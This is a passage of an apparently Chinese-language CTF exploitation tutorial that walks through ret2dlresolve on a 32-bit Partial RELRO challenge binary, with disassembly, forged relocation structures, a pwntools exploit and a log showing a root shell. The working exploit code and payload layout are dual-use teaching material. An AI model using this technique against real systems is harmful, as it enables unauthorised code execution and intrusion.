    write(1, buf, strlen(buf));  // 直接写 fd 1，打印 23 字节欢迎串，不走 stdio 缓冲
    vuln();                      // 进入溢出处：read(0, buf, 256)
    return 0;
}
```

`buf` 在 `ebp-0x6c`，`read` 读 256 字节，`buf → 返回地址` = `0x70`（112）：

```shell
$ objdump -d challenges/ret2dlresolve/32/partial-relro/main_partial_relro_32 --disassemble=vuln \
    | grep -E "0x6c|0x100|leave|ret"
 8048513: 8d 55 94              lea    -0x6c(%ebp),%edx    ; setbuf(stdin, buf)
 8048523: 68 00 01 00 00        push   $0x100              ; read 的长度 256
 8048528: 8d 45 94              lea    -0x6c(%ebp),%eax    ; buf
 804853a: c9                    leave
 804853b: c3                    ret
```

从 `ebp-0x6c` 起写 0x100 字节，越过保存的 `ebp`（4 字节）和返回地址（4 字节）后还剩
`0x100 - 0x74 = 0x8c` 字节，ROP 链和伪造结构都放得下。

它是 **Partial RELRO**：`.got.plt` 可写、`.rel.plt` 只读，动态链接器仍按延迟绑定工作——
于是可以不泄露任何地址，让链接器自己把 `system` 解析出来。

**延迟绑定**：第一次调用某个 libc 函数时，PLT 里跳的是桩，不是真函数：

```asm
08048390 <read@plt>:
 8048390: jmp  *0x804a010       ; GOT 里此刻是 0x08048396，即下一条指令
 8048396: push $0x8             ; reloc_index = 0x8（.rel.plt 的字节偏移）
 804839b: jmp  8048370 <.plt>   ; PLT0
08048370 <.plt>:
 8048370: push 0x804a004        ; link_map
 8048376: jmp  *0x804a008       ; _dl_runtime_resolve
```

`_dl_runtime_resolve(link_map, reloc_index)` 的动作固定：按 `reloc_index` 去 `JMPREL`（`.rel.plt`）
取出 `Elf32_Rel`，顺着 `r_info` 找到 `Elf32_Sym`，再按 `st_name` 去 `STRTAB` 取出符号名，
解析出地址后写回 `r_offset`，最后跳到这个地址。

以 `read` 为例，整条路径是：

```
push $0x8                     → reloc_index = 0x8
0x08048324 + 0x8 = 0x0804832c → .rel.plt 里第 2 条：r_offset=0x0804a010, 符号 read
STRTAB + st_name              → 字符串 "read"
查 libc                        → read 的运行时地址
写回 0x0804a010               → 这个 GOT 槽从此存着真实地址
jmp 该地址                     → 进入 libc 的 read
```

`push` 的立即数就是 `reloc_index`，单位是字节，每个桩各不相同：

```
setbuf@plt               push $0x0     → .rel.plt + 0x0（第 1 条）
read@plt                 push $0x8     → .rel.plt + 0x8（第 2 条）
strlen@plt               push $0x10    → .rel.plt + 0x10（第 3 条）
__libc_start_main@plt    push $0x18    → .rel.plt + 0x18（第 4 条）
write@plt                push $0x20    → .rel.plt + 0x20（第 5 条）
```

每条 `Elf32_Rel` 占 8 字节，`0x8 / 8 = 1`，所以 `read` 是第 2 条记录。

**① 第一段：让 read 把结构写进 bss**

`vuln` 里的 `read` 写完 256 字节后执行 `leave; ret`，第一跳落到 `read@plt`（`0x08048390`）：
伪造结构还在我们手里，得先让程序自己读一次，把它写进 bss 的 `0x0804ae00`。

```
0x74  0x0804836a   read 的返回地址：add esp,8; pop ebx; ret
0x78  0              read 的 fd = 0
0x7c  0x0804ae00     read 的缓冲区（bss）
0x80  44             read 的长度
```

![整条链：`0x70` 是 `read@plt`（第一跳），`0x74` 是它的返回地址，`0x78`～`0x80` 是 `read` 的三个参数；`0x84` 起是第二段：`PLT0`、`reloc_index`、返回地址、参数](figures/fig-dl-read.png)

`read` 返回后，`0x74` 那个 gadget 把这三个参数弹掉，`esp` 到 `0x84`，`ret` 进入第二段。

**② 这 44 字节里是什么**

```
+0x00  "system\0"     符号名
+0x08  填充 4 字节
+0x0c  Elf32_Sym      st_name 指回 +0x00
+0x1c  Elf32_Rel      r_info 指向 +0x0c
+0x24  "/bin/sh\0"    第二段里 system 的参数
```

![这 44 字节的排布：`+0x00` 是字符串，`+0x0c` 是假 `Elf32_Sym`，`+0x1c` 是假 `Elf32_Rel`，`+0x24` 是参数](figures/fig-dl-payload.png)

两个结构就是链接器要找的东西：

```c
typedef struct { Elf32_Addr r_offset; Elf32_Word r_info; } Elf32_Rel;
typedef struct { Elf32_Word st_name; Elf32_Addr st_value;
                 Elf32_Word st_size; unsigned char st_info, st_other;
                 Elf32_Half st_shndx; } Elf32_Sym;
```

其中两个字段决定一切：

- `r_info = (sym_index << 8) | 7`：低 8 位 `7` 表示 `R_386_JMP_SLOT`（链接器会断言检查），高 24 位是假 `Elf32_Sym` 的序号；
- `st_name`：假 `Elf32_Sym` 到 `"system"` 字符串的偏移，`DT_STRTAB + 0x2b94 = 0x0804ae00`。

![两个假结构和字符串的引用关系：`r_info` 指向假 `Elf32_Sym`，`st_name` 指向 `"system"`](figures/fig-fake-reloc.png)

有了这两项，链接器读到的符号名就是 `"system"`；结构末尾同时放了 `"/bin/sh\0"`，第二段用它的地址当参数。

逐字段如下（地址 = `0x804ae00` + 偏移）：

| 偏移 | 字节 | 字段 | 值 |
| --- | --- | --- | --- |
| `+0x00` | `73 79 73 74 65 6d 00 61` | 伪 strtab | `"system\0a"` |
| `+0x08` | `63 61 61 61` | 填充 | `"caaa"`（链接器不读） |
| `+0x0c` | `94 2b 00 00` | `st_name` | `0x2b94` |
| `+0x10` | `00 00 00 00` | `st_value` | `0` |
| `+0x14` | `00 00 00 00` | `st_size` | `0` |
| `+0x18` | `00 00 00 00` | `st_info` / `st_other` / `st_shndx` | `0` / `0` / `0` |
| `+0x1c` | `00 ae 04 08` | `r_offset` | `0x0804ae00` |
| `+0x20` | `07 c4 02 00` | `r_info` | `0x0002c407` |
| `+0x24` | `2f 62 69 6e 2f 73 68 00` | 参数 | `"/bin/sh\0"` |

三个数怎么算（容器内可直接跑）：

```bash
python3 - <<'EOF'
from pwn import *
elf = ELF("challenges/ret2dlresolve/32/partial-relro/main_partial_relro_32")
strtab = elf.dynamic_value_by_tag("DT_STRTAB")   # 0x804826c
symtab = elf.dynamic_value_by_tag("DT_SYMTAB")   # 0x80481cc
jmprel = elf.dynamic_value_by_tag("DT_JMPREL")   # 0x8048324
d = 0x804ae00                                     # 伪造结构起始地址
print(hex(d - strtab), hex(((d + 0xc - symtab) // 16 << 8) | 7), hex(d + 0x1c - jmprel))
EOF
# 输出：0x2b94 0x2c407 0x2af8
```

| 数 | 怎么算 | 干什么用 |
| --- | --- | --- |
| `0x2af8` | `0x0804ae1c − DT_JMPREL(0x08048324)` | 第二段交给链接器的 `reloc_index` |
| `0x2c407` | `((0x0804ae0c − DT_SYMTAB(0x080481cc)) / 16 << 8) \| 7` | `r_info`：指向假 `Elf32_Sym` |
| `0x2b94` | `0x0804ae00 − DT_STRTAB(0x0804826c)` | `st_name`：指向 `"system"` |

**③ 第二段：PLT0 解析并调用**

```
0x84  0x08048370   PLT0
0x88  0x00002af8   reloc_index：JMPREL + 0x2af8 = 0x0804ae1c（我们写的假 Rel）
0x8c  'haaa'       system 的返回地址
0x90  0x0804ae24   参数：指向 44 字节末尾的 "/bin/sh\0"
```

`PLT0` 压入 `link_map` 后交给 `_dl_runtime_resolve`。链接器按 `0x2af8` 读到我们的 `Elf32_Rel`，
顺着 `r_info` 读到我们的 `Elf32_Sym`，再按 `st_name` 取到 `"system"`，查出地址写回 `r_offset`，
然后跳进去。跳进去时栈上是 `[esp] = 'haaa'`、`[esp+4] = 0x804ae24`，`system` 按 cdecl 拿到的
参数就是 `"/bin/sh"`。

整个攻击只有这两段：**第一段写数据，第二段让链接器解析并调用。**


**payload**：

```python
elf = ELF(BIN)
rop = ROP(elf)
dl  = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])

rop.read(0, dl.data_addr, len(dl.payload))   # 1) 把伪造结构读进 bss
rop.ret2dlresolve(dl)                        # 2) PLT0 + 假重定位下标 + 参数
sh.sendline(flat({112: rop.chain(), 256: dl.payload}))
```

`flat({112: ..., 256: ...})` 里那个 256：`vuln` 的 `read` 一次只吃 256 字节，前 256 字节是溢出和链，
伪造结构排在 256 之后，留在管道里，正好被链上的 `read(0, 0x804ae00, 44)` 读进 bss——一次 `sendline` 完成两段输入。

**实践**：

```bash
$ PROVE=1 python3 exploits/ret2dlresolve.py
```

```
[*] 伪造结构写入地址 data_addr = 0x804ae00, 大小 44 字节
[+] Starting local process './challenges/ret2dlresolve/32/partial-relro/main_partial_relro_32': pid 87
__PWNED_RET2DLRESOLVE__
uid=0(root) gid=0(root) groups=0(root)
[+] ret2dlresolve 利用成功
```
